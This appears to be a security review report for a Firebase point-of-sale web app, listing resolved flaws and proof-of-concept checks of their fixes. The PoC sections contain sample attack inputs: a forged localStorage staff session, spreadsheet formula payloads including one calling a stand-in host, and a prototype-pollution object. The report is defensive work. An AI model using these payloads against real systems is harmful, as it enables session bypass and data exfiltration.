# Security Summary

**Reviewed Files**: 65
**Issues Resolved**: 11

### Issues Resolved
| Area | File | Line | What Was Happening | Impact | Status | How It Was Fixed |
|---|---|---|---|---|---|---|
| Staff Session Forgery & Verified Email Bypass | `src/context/AuthContext.tsx` | 319 | `localStorage` caches (`store_pos_staff_session_v2`, `store_pos_owner_verified_emails_v1`) could restore a role session or bypass email verification checks without matching active Firebase authentication. | High | Fixed | Removed owner verified-email caching, required active Firebase `onAuthStateChanged` session plus matching `uid` for Staff restoration, and enforced `user.emailVerified === true` for Store Owner access. |
| Weak Staff PIN Hash | `src/utils/securityGuards.ts` | 152 | Staff PIN metadata used a single lightweight custom hash without per-salt key stretching. | High | Fixed | Upgraded PIN hashing to Web Crypto `PBKDF2-SHA256` (`100,000` iterations with a random 16-byte salt) while preserving seamless backward verification of existing `pinh_` records. |
| Missing Server-Side Verified Email & Category RBAC | `firestore.rules` | 28 | Firestore rules checked owner email claim without enforcing `email_verified == true` and allowed counter staff to delete categories and submit unconstrained fields. | High | Fixed | Required `request.auth.token.email_verified == true` on owner and hidden admin checks, restricted `categories` deletion strictly to verified owners, added `hasAll`/`hasOnly` field allowlists, and enforced due balance invariants. |
| Client Category Delete Exposure | `src/context/InventoryContext.tsx` | 4099 | `deleteCategory` could be invoked from non-owner sessions and the delete button remained visible in the sub-category modal. | Medium | Fixed | Restricted `deleteCategory` strictly to verified Store Owners in both `InventoryContext.tsx` and the `MatrixCreator.tsx` modal UI. |
| Spreadsheet Formula Cell Injection | `src/utils/sheetsDiff.ts` | 50 | Raw SKU, product names, customer names, and notes starting with `=`, `+`, `-`, `@`, or whitespace could execute spreadsheet formulas when synced via Google Sheets `USER_ENTERED`. | High | Fixed | Added `sanitizeSheetTextCell()` to prefix formula-triggering values with an apostrophe across `googleSheets.ts` exports while normalizing safely during diffing. |
| Barcode Tag Print HTML Injection | `src/utils/exportTagSheetHtml.ts` | 46 | Printable HTML strings (`cardsHtml`) were interpolated directly into the exported tag-sheet document without tag or attribute filtering. | High | Fixed | Added `sanitizeTagCardsHtml()` to strip `<script>`, `<iframe>`, `<object>`, `<embed>`, `<style>`, `<link>`, `<meta>`, `<base>`, `<form>`, `<foreignObject>`, inline `on*` handlers, and dangerous URLs while keeping `<svg>` barcodes intact. |
| Unbounded JSON Backup Import | `src/utils/importValidation.ts` | 78 | Uploaded JSON backup files were parsed without file-size caps, prototype-pollution key checks, or strict schema allowlists. | Medium | Fixed | Added `validateAndSanitizeImportPayload()` enforcing a 5 MB limit, rejecting `__proto__`/`constructor`/`prototype` keys, validating IDs/enums/numbers, and stripping unknown properties in `importDataJson`. |
| Sign-Out Cache Persistence & Overwrites | `src/context/AuthContext.tsx` | 819 | Sensitive `localStorage` caches and in-memory customer/ledger arrays lingered after sign-out, and debounced saves could write stale data after logout. | Medium | Fixed | Added `purgeSensitiveLocalCaches()` on sign-out, cleared sensitive in-memory state on sign-out transitions, and gated debounced cache writes behind an active authenticated role check. |
| Cookie Transport Flag | `src/utils/runtimeGate.ts` | 294 | Gate preference cookies were written without `; Secure` when running over HTTPS. | Low | Fixed | Automatically appends `; Secure` when `window.location.protocol === 'https:'`. |
| Bot Protection Readiness (App Check) | `src/services/firebase.ts` | 32 | Firebase App Check with reCAPTCHA v3 was not wired in client initialization for future domain launch. | Medium | Fixed | Added conditional `initializeAppCheck` with `ReCaptchaV3Provider` activated automatically when `VITE_RECAPTCHA_SITE_KEY` is provided. |
| Pre-Launch Domain & Key Hardening | `.env.example` | 1 | Sample PIN (`1234`), HTTP referrer API restrictions, authorized custom domain, and reCAPTCHA v3 site key remain open until domain purchase and production launch. | Medium | Needs Follow-Up | When buying your domain: rotate the sample PIN `1234`, add your domain to Firebase Authorized Domains, lock the Firebase web API key by HTTP referrer in Google Cloud Console, and configure `VITE_RECAPTCHA_SITE_KEY`. |

### Safeguards Verified
| Area | File | How It's Protected |
|---|---|---|
| Owner Email & Password Sign-In | `src/components/LoginScreen.tsx` | Restricts Store Owner login to allowlisted Email/Password accounts, gated strictly on Firebase `emailVerified === true` and server-side owner allowlist checks. |
| Firestore Rule Enforcement | `firestore.rules` | Enforces verified email claims, PBKDF2 PIN hash format checks, due payment sum bounds (`paid + due <= total`), and closed document field allowlists on `store-inventory`. |
| Backup & File Import Validation | `src/utils/importValidation.ts` | Enforces 5 MB maximum upload size, blocks prototype pollution, validates document IDs, and normalizes all entity arrays through strict allowlists before state or cloud writes. |
| HTML & Spreadsheet Export Safety | `src/utils/exportTagSheetHtml.ts` | Neutralizes dangerous DOM tags/event handlers in printable barcode tag sheets and escapes spreadsheet formula triggers in Google Sheets syncs. |

---

## PoC Verification

### 1. Forged Staff Session in `localStorage`
#### Summary
| Field | Value |
|---|---|
| Issue Type | Client Session Trust / Missing Active Auth Check |
| Impact | High |
| Affected File | `src/context/AuthContext.tsx:319` |
| Test Scenario | Inject `{"role":"staff","timestamp":<now>,"staffName":"Admin"}` into `localStorage['store_pos_staff_session_v2']` while signed out (`auth.currentUser === null`). |

#### How It Was Fixed
Session hydration on reload now runs inside Firebase `onAuthStateChanged` and verifies both an active authenticated Firebase session and a matching `uid` before restoring Shop Floor Staff mode.

#### Step-by-Step Trace
| Step | What Happens in the Code | Outcome |
|---|---|---|
| 1 | Browser boots and reads storage in `AuthContext` | Spoofed `store_pos_staff_session_v2` entry detected |
| 2 | `onAuthStateChanged` evaluates `user === null` (`src/context/AuthContext.tsx:266`) | Rejects unauthenticated session restoration and keeps login screen active |
| 3 | Signing out calls `purgeSensitiveLocalCaches()` (`src/context/AuthContext.tsx:819`) | Sensitive local storage keys cleared immediately |

#### Conclusion
**Fix Verified** - Writing a Staff session JSON object directly to browser storage cannot bypass authentication without a matching active Firebase session.

---

### 2. Unverified Owner Account Claim on Protected Collections
#### Summary
| Field | Value |
|---|---|
| Issue Type | Missing Email Verification Enforcement |
| Impact | High |
| Affected File | `firestore.rules:28` |
| Test Scenario | Attempt to sign in or read/write `/owner_accounts/{email}` and owner-only settings using an email/password Firebase account whose `email_verified` claim is `false`. |

#### How It Was Fixed
Both the client owner login handler (`signInAdmin`) and the deployed Firestore security rules (`isHiddenMasterAdmin()`, `isRegisteredOwner()`, `/owner_accounts`) require `email_verified == true`.

#### Step-by-Step Trace
| Step | What Happens in the Code | Outcome |
|---|---|---|
| 1 | Unverified Firebase user attempts owner sign-in or Firestore request | Reaches auth check |
| 2 | Client checks `!cred.user.emailVerified` (`src/context/AuthContext.tsx:637`) and calls `fbSignOut(auth)` | Blocked on client; verification link triggered if needed |
| 3 | Direct Firestore API call hits `request.auth.token.email_verified == true` (`firestore.rules:53`) | **Blocked by Server Rules** (`permission-denied`) |

#### Conclusion
**Fix Verified** - Unverified accounts matching an owner email address cannot unlock the Owner portal or pass Firestore security rules.

---

### 3. Spreadsheet Formula Cell Injection on Google Sheets Sync
#### Summary
| Field | Value |
|---|---|
| Issue Type | Unescaped Spreadsheet Formula Payload |
| Impact | High |
| Affected File | `src/utils/sheetsDiff.ts:50` |
| Test Scenario | Save a due note or product name containing `=CMD("calc")` or `@IMPORTXML("https://evil.test")` and trigger a Google Sheets `USER_ENTERED` sync. |

#### How It Was Fixed
All text fields written by `googleSheets.ts` pass through `sanitizeSheetTextCell()`, which prepends an apostrophe whenever trimmed or leading characters match formula triggers (`=`, `+`, `-`, `@`, `\t`, `\r`, `\n`).

#### Step-by-Step Trace
| Step | What Happens in the Code | Outcome |
|---|---|---|
| 1 | Malicious string `=CMD("calc")` passes into Google Sheets export mapper (`src/services/googleSheets.ts:1046`) | Reaches sanitizer |
| 2 | `sanitizeSheetTextCell()` matches leading formula trigger (`src/utils/sheetsDiff.ts:50`) | Prefixes `'` -> `'=CMD("calc")` |
| 3 | Google Sheets receives literal text cell via `USER_ENTERED` | **Handled Safely as Plain Text** |

#### Conclusion
**Fix Verified** - Formula payloads in product names, SKUs, or notes are neutralized into inert plain-text cells before leaving the app.

---

### 4. Prototype Pollution & Oversized Backup JSON Upload
#### Summary
| Field | Value |
|---|---|
| Issue Type | Unvalidated File Import |
| Impact | Medium |
| Affected File | `src/utils/importValidation.ts:78` |
| Test Scenario | Import a malformed backup JSON exceeding 5 MB or containing `{"categories":[{"id":"x","__proto__":{"polluted":true}}]}`. |

#### How It Was Fixed
`importDataJson` passes uploaded content through `validateAndSanitizeImportPayload()`, which enforces a strict byte cap, scans parsed trees for unsafe prototype keys, validates document IDs/enums/numbers, and reconstructs records using per-entity allowlists.

#### Step-by-Step Trace
| Step | What Happens in the Code | Outcome |
|---|---|---|
| 1 | Backup JSON enters `importDataJson` (`src/context/InventoryContext.tsx:5555`) | Routed to validator |
| 2 | `validateAndSanitizeImportPayload` enforces size limit (`<= 5 MB`) and scans object keys (`src/utils/importValidation.ts:95`) | Rejects oversized payload or `"__proto__"` key |
| 3 | Import aborts before mutating state or Firestore | **Handled Safely** |

#### Conclusion
**Fix Verified** - Oversized, malformed, or prototype-polluting backup files are rejected prior to state updates or database writes.

---

### 5. Sub-Category Deletion by Counter Staff
#### Summary
| Field | Value |
|---|---|
| Issue Type | Overprivileged Role Action |
| Impact | Medium |
| Affected File | `firestore.rules:522` |
| Test Scenario | Sign in as Shop Floor Staff (sample PIN `1234`), open Product Creator -> Manage Sub-Categories, or issue a direct Firestore `delete` on `/categories/{categoryId}`. |

#### How It Was Fixed
Sub-category delete controls are hidden for Staff in `MatrixCreator.tsx`, `deleteCategory()` in `InventoryContext.tsx` rejects non-owner calls, and `firestore.rules` permits `delete` on `/categories/{categoryId}` only for `isOwnerAdmin()`.

#### Step-by-Step Trace
| Step | What Happens in the Code | Outcome |
|---|---|---|
| 1 | Counter Staff opens Manage Sub-Categories (`src/components/MatrixCreator.tsx`) | Delete button is omitted (`isOwnerAdmin` check) |
| 2 | Direct `deleteCategory()` invocation hits owner guard (`src/context/InventoryContext.tsx:4099`) | Returns permission rejection |
| 3 | Direct Firestore `delete` hits `allow delete: if isOwnerAdmin()` (`firestore.rules:532`) | **Blocked by Server Rules** |

#### Conclusion
**Fix Verified** - Shop Floor Staff can create products and manage inventory without being able to delete store categories in either the UI or Firestore.
